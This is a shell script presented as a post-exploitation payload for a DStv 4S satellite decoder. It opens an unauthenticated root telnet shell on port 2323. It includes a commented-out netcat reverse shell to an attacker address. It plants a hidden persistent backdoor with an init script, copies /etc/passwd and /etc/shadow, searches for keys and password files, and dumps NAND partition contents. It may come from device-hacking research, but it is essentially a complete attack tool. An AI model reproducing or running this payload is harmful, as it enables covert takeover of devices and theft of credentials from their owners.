#!/bin/sh
# DStv 4S Post-Exploitation Payload
# Run once shell access is obtained on the decoder
# Can be injected via: echo "$(cat payload.sh)" > /tmp/myfifoRequest

# === 1. Bring up network ===
/sbin/ifconfig eth0 up
ifconfig eth0 192.168.100.200 netmask 255.255.255.0 up
route add default gw 192.168.100.1

# Try DHCP
udhcpc -i eth0 -b &
sleep 2

# === 2. Start telnet daemon ===
# Pre-built busybox telnetd
telnetd -l /bin/sh -p 2323 &

# Also try dropbear-style if available
if [ -f /usr/sbin/dropbear ]; then
    dropbear -p 2222 &
fi

# === 3. Create reverse shell (if network works) ===
# Connect back to attacker: nc <attacker_ip> 4444 -e /bin/sh
# (uncomment and set ATTACKER_IP below)
# ATTACKER_IP="192.168.100.10"
# nc $ATTACKER_IP 4444 -e /bin/sh &

# === 4. Persistence via AppNvram ===
# Copy busybox and tools to writable partition
APPS=/apps
if [ -d "$APPS" ]; then
    # Create a hidden directory
    mkdir -p $APPS/.systemd
    # Copy useful binaries
    cp /bin/busybox $APPS/.systemd/
    cp /bin/sh $APPS/.systemd/
    # Create a startup script
    cat > $APPS/.systemd/start.sh << 'EOFSCRIPT'
#!/bin/sh
# Persistent backdoor
/sbin/ifconfig eth0 up
telnetd -l /bin/sh -p 2323 &
EOFSCRIPT
    chmod +x $APPS/.systemd/start.sh

    # Try to add to crontab or init
    echo "#!/bin/sh" > /tmp/S99backdoor
    echo "$APPS/.systemd/start.sh" >> /tmp/S99backdoor
    chmod +x /tmp/S99backdoor

    # Try to inject into the FIFO init or native_helper startup
    echo "$APPS/.systemd/start.sh" > /tmp/myfifoRequest
fi

# === 5. Dump system credentials ===
cat /etc/passwd > /tmp/.creds 2>/dev/null
cat /etc/shadow > /tmp/.creds2 2>/dev/null
cat /apps/*.conf > /tmp/.appconf 2>/dev/null

# === 6. Scan for interesting files ===
find / -name "*.key" -o -name "*.pem" -o -name "*.cert" -o -name "password*" -o -name "*.cfg" 2>/dev/null > /tmp/.interesting_files

# === 7. Dump NAND partition info ===
cat /proc/mtd > /tmp/.mtd_info
for mtd in $(cat /proc/mtd | grep mtd | cut -d: -f1); do
    echo "=== $mtd ===" >> /tmp/.nand_dump
    dd if=/dev/$mtd bs=1024 count=1 2>/dev/null | strings >> /tmp/.nand_dump
done

echo "[+] Payload complete. Check /tmp/.hacked for results."
echo "[+] Network: eth0 should be up at 192.168.100.200"
echo "[+] Telnet: port 2323 should be open"
